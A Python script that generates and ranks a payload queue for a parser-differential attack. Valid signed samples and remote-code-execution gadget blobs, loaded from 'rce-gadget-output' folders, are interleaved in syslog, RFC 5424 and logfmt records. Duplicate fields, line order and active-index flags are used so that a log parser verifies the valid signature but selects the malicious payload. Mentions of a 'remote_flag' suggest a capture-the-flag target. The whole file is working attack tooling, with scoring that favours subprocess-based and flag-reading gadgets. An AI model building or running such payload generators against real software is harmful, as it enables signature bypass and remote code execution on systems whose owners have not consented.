#!/usr/bin/env python3
"""Build a compact queue for syslog/logfmt-style inner parser differentials."""
from __future__ import annotations

import binascii
import hashlib
import importlib.util
import json
import re
import sys
import time
from pathlib import Path
from typing import Any

HERE = Path(__file__).resolve().parent
ORACLE = HERE / "live_logic_bypass_oracle.py"
OUT_ROOT = HERE / "inner-syslog-logfmt-payloads"


def load_oracle():
    spec = importlib.util.spec_from_file_location("live_logic_bypass_oracle", ORACLE)
    mod = importlib.util.module_from_spec(spec)
    sys.modules[spec.name] = mod
    assert spec.loader is not None
    spec.loader.exec_module(mod)
    return mod


def safe(text: str) -> str:
    return re.sub(r"[^A-Za-z0-9_.-]+", "_", text)[:180]


def latest_b64_files() -> list[Path]:
    files: list[Path] = []
    for root_name in ("rce-gadget-output", "manual-minimal-gadget-output"):
        dirs = sorted((HERE / root_name).glob("*/remote_flag"))
        if dirs:
            files.extend(sorted(dirs[-1].glob("*.b64.txt")))
    if not files:
        raise SystemExit("no remote_flag b64 files found; run RCE gadget builders first")
    return files


def outer_hex(inner: bytes) -> bytes:
    return binascii.hexlify(inner)


def q(value: bytes) -> bytes:
    return b'"' + value.replace(b"\\", b"\\\\").replace(b'"', b'\\"') + b'"'


def bare_kv(key: bytes, value: bytes) -> bytes:
    return key + b"=" + value


def quoted_kv(key: bytes, value: bytes) -> bytes:
    return key + b"=" + q(value)


def rfc3164(line: bytes, pri: int = 134) -> bytes:
    return b"<" + str(pri).encode() + b">Jul 06 02:09:00 cucumber-farm app[404]: " + line


def rfc5424(message: bytes, structured: bytes = b"-", pri: int = 134) -> bytes:
    return b"<" + str(pri).encode() + b">1 2026-07-06T02:09:00Z cucumber-farm app 404 SAVE " + structured + b" " + message


def sd_element(name: bytes, values: list[tuple[bytes, bytes]]) -> bytes:
    parts = [name]
    for key, value in values:
        parts.append(key + b"=" + q(value))
    return b"[" + b" ".join(parts) + b"]"


def score(rec: dict[str, Any]) -> int:
    variant = str(rec.get("rce_variant", ""))
    pattern = str(rec.get("pattern", ""))
    log_shape = str(rec.get("log_shape", ""))
    value = 0
    if "subprocess_getoutput" in variant:
        value += 180
    if "flagonly" in variant:
        value += 120
    if "noeval" in variant:
        value += 90
    if "manual_noeval" in variant:
        value += 90
    if variant.startswith("p0_"):
        value += 70
    if "_state" in variant:
        value += 35
    if "valid_then_rce" in pattern or "active_next" in pattern or "index_one" in pattern:
        value += 70
    if "rce_then_valid" in pattern or "active_current" in pattern or "index_zero" in pattern:
        value += 35
    if "full_inner" in pattern or "structured" in pattern:
        value += 25
    if log_shape == "rfc5424":
        value += 15
    if log_shape == "logfmt":
        value += 10
    value -= int(rec.get("body_len", 0)) // 700
    return value


def feature_keys(rec: dict[str, Any]) -> list[str]:
    variant = str(rec.get("rce_variant", ""))
    return [
        f"pattern:{rec.get('pattern')}",
        f"fieldset:{rec.get('fieldset')}",
        f"log_shape:{rec.get('log_shape')}",
        f"value_mode:{rec.get('value_mode')}",
        "style:subprocess_getoutput" if "subprocess_getoutput" in variant else "",
        "style:manual" if "manual_noeval" in variant else "",
        "style:p0" if variant.startswith("p0_") else "",
        "style:state" if "_state" in variant else "",
        "style:flagonly" if "flagonly" in variant else "",
    ]


def make_records(valid_b64: bytes, valid_digest: bytes, rce_b64: bytes) -> list[tuple[str, str, str, str, bytes]]:
    fieldsets = [
        ("save_digest", b"save", b"digest"),
        ("payload_sig", b"payload", b"sig"),
        ("data_hash", b"data", b"hash"),
    ]
    encoders = [
        ("bare", bare_kv),
        ("quoted", quoted_kv),
    ]
    rows: list[tuple[str, str, str, str, bytes]] = []
    valid_inner = valid_b64 + valid_digest
    rce_inner = rce_b64 + valid_digest

    for fieldset, payload_key, digest_key in fieldsets:
        for value_mode, encoder in encoders:
            valid = b" ".join([encoder(payload_key, valid_b64), encoder(digest_key, valid_digest), b"record=current", b"active=false"])
            rce = b" ".join([encoder(payload_key, rce_b64), encoder(digest_key, valid_digest), b"record=next", b"active=true"])
            rows.extend(
                [
                    ("logfmt_duplicate_fields_valid_then_rce", fieldset, value_mode, "logfmt", b" ".join([valid, rce, b"active_record=next"])),
                    ("logfmt_duplicate_fields_rce_then_valid", fieldset, value_mode, "logfmt", b" ".join([rce, valid, b"active_record=current"])),
                    ("logfmt_two_lines_valid_then_rce", fieldset, value_mode, "logfmt", valid + b"\n" + rce + b"\nactive_record=next\n"),
                    ("logfmt_two_lines_rce_then_valid", fieldset, value_mode, "logfmt", rce + b"\n" + valid + b"\nactive_record=current\n"),
                    ("rfc3164_two_lines_valid_then_rce", fieldset, value_mode, "rfc3164", rfc3164(valid) + b"\n" + rfc3164(rce) + b"\n"),
                    ("rfc3164_two_lines_rce_then_valid", fieldset, value_mode, "rfc3164", rfc3164(rce) + b"\n" + rfc3164(valid) + b"\n"),
                    (
                        "rfc5424_structured_valid_then_rce",
                        fieldset,
                        value_mode,
                        "rfc5424",
                        rfc5424(b"record=current", sd_element(b"save@32473", [(payload_key, valid_b64), (digest_key, valid_digest)]))
                        + b"\n"
                        + rfc5424(b"record=next active_record=next", sd_element(b"save@32473", [(payload_key, rce_b64), (digest_key, valid_digest)]))
                        + b"\n",
                    ),
                    (
                        "rfc5424_structured_rce_then_valid",
                        fieldset,
                        value_mode,
                        "rfc5424",
                        rfc5424(b"record=next", sd_element(b"save@32473", [(payload_key, rce_b64), (digest_key, valid_digest)]))
                        + b"\n"
                        + rfc5424(b"record=current active_record=current", sd_element(b"save@32473", [(payload_key, valid_b64), (digest_key, valid_digest)]))
                        + b"\n",
                    ),
                ]
            )

    for value_mode, encoder in encoders:
        valid = encoder(b"inner", valid_inner)
        rce = encoder(b"inner", rce_inner)
        rows.extend(
            [
                ("logfmt_full_inner_duplicate_valid_then_rce", "inner", value_mode, "logfmt", b" ".join([valid, rce, b"active_record=next"])),
                ("logfmt_full_inner_duplicate_rce_then_valid", "inner", value_mode, "logfmt", b" ".join([rce, valid, b"active_record=current"])),
                (
                    "logfmt_full_inner_active_next",
                    "inner",
                    value_mode,
                    "logfmt",
                    b" ".join([encoder(b"current", valid_inner), encoder(b"next", rce_inner), b"active=next"]),
                ),
                (
                    "logfmt_full_inner_active_current",
                    "inner",
                    value_mode,
                    "logfmt",
                    b" ".join([encoder(b"next", rce_inner), encoder(b"current", valid_inner), b"active=current"]),
                ),
                (
                    "logfmt_full_inner_index_one",
                    "inner",
                    value_mode,
                    "logfmt",
                    b" ".join([encoder(b"inner0", valid_inner), encoder(b"inner1", rce_inner), b"active_index=1"]),
                ),
                (
                    "logfmt_full_inner_index_zero",
                    "inner",
                    value_mode,
                    "logfmt",
                    b" ".join([encoder(b"inner1", rce_inner), encoder(b"inner0", valid_inner), b"active_index=0"]),
                ),
                ("rfc3164_full_inner_valid_then_rce", "inner", value_mode, "rfc3164", rfc3164(valid + b" record=current") + b"\n" + rfc3164(rce + b" record=next active=next") + b"\n"),
                (
                    "rfc5424_full_inner_structured_valid_then_rce",
                    "inner",
                    value_mode,
                    "rfc5424",
                    rfc5424(b"record=current", sd_element(b"save@32473", [(b"inner", valid_inner)]))
                    + b"\n"
                    + rfc5424(b"record=next active=next", sd_element(b"save@32473", [(b"inner", rce_inner)]))
                    + b"\n",
                ),
            ]
        )
    return rows


def main() -> int:
    oracle = load_oracle()
    sample = oracle.SAMPLES[5]
    valid_b64 = sample["b64"].encode("ascii")
    valid_digest = sample["digest"].encode("ascii")

    candidates: list[dict[str, Any]] = []
    for variant_path in latest_b64_files():
        variant_name = variant_path.stem.replace(".b64", "")
        rce_b64 = variant_path.read_bytes().strip()
        for pattern_name, fieldset, value_mode, log_shape, inner in make_records(valid_b64, valid_digest, rce_b64):
            body = outer_hex(inner)
            candidates.append(
                {
                    "label": safe(f"{len(candidates):05d}_syslog_logfmt_{pattern_name}_{fieldset}_{value_mode}_{log_shape}_{variant_name}.bak"),
                    "body": body,
                    "loader_target": "rce_inner_syslog_logfmt",
                    "rce_variant": variant_name,
                    "pattern": pattern_name,
                    "fieldset": fieldset,
                    "value_mode": value_mode,
                    "log_shape": log_shape,
                    "inner_len": len(inner),
                    "body_len": len(body),
                    "body_sha256": hashlib.sha256(body).hexdigest(),
                    "note": "valid signed sample and RCE material are embedded in syslog/logfmt records to target log parser selection bugs",
                }
            )

    candidates.sort(key=lambda rec: (-score(rec), rec["body_len"], rec["label"]))
    selected: list[dict[str, Any]] = []
    covered = set()
    selected_hashes = set()
    required = {key for rec in candidates for key in feature_keys(rec) if key}
    for rec in candidates:
        rec_hash = rec["body_sha256"]
        if rec_hash in selected_hashes:
            continue
        gain = len({key for key in feature_keys(rec) if key and key not in covered})
        if gain or len(selected) < 64:
            selected.append(rec)
            selected_hashes.add(rec_hash)
            covered.update(key for key in feature_keys(rec) if key)
        if len(selected) >= 96 and covered >= required:
            break
    for rec in candidates:
        if len(selected) >= 96:
            break
        if rec["body_sha256"] in selected_hashes:
            continue
        selected.append(rec)
        selected_hashes.add(rec["body_sha256"])

    out_dir = OUT_ROOT / time.strftime("%Y%m%d-%H%M%S")
    payload_dir = out_dir / "payloads"
    payload_dir.mkdir(parents=True, exist_ok=True)
    manifest_rows = []
    for idx, rec in enumerate(selected, 1):
        dst = payload_dir / rec["label"]
        dst.write_bytes(rec.pop("body"))
        rec["selected_file"] = str(dst.relative_to(HERE))
        rec["inner_syslog_logfmt_rank"] = idx
        rec["inner_syslog_logfmt_score"] = score(rec)
        manifest_rows.append(rec)

    counts: dict[str, dict[str, int]] = {"patterns": {}, "fieldsets": {}, "value_modes": {}, "log_shapes": {}, "variants": {}}
    for rec in manifest_rows:
        for bucket, key_name in (
            ("patterns", str(rec.get("pattern"))),
            ("fieldsets", str(rec.get("fieldset"))),
            ("value_modes", str(rec.get("value_mode"))),
            ("log_shapes", str(rec.get("log_shape"))),
            ("variants", str(rec.get("rce_variant"))),
        ):
            counts[bucket][key_name] = counts[bucket].get(key_name, 0) + 1

    manifest = {
        "sample_id": sample["id"],
        "sample_digest": sample["digest"],
        "candidate_count": len(candidates),
        "selected_count": len(manifest_rows),
        "coverage_feature_count": len(covered),
        "required_feature_count": len(required),
        "counts": counts,
        "selected": manifest_rows,
    }
    (out_dir / "manifest.json").write_text(json.dumps(manifest, ensure_ascii=False, indent=2, sort_keys=True), encoding="utf-8")
    print(json.dumps(manifest, ensure_ascii=False, indent=2, sort_keys=True))
    return 0 if manifest_rows else 1


if __name__ == "__main__":
    raise SystemExit(main())
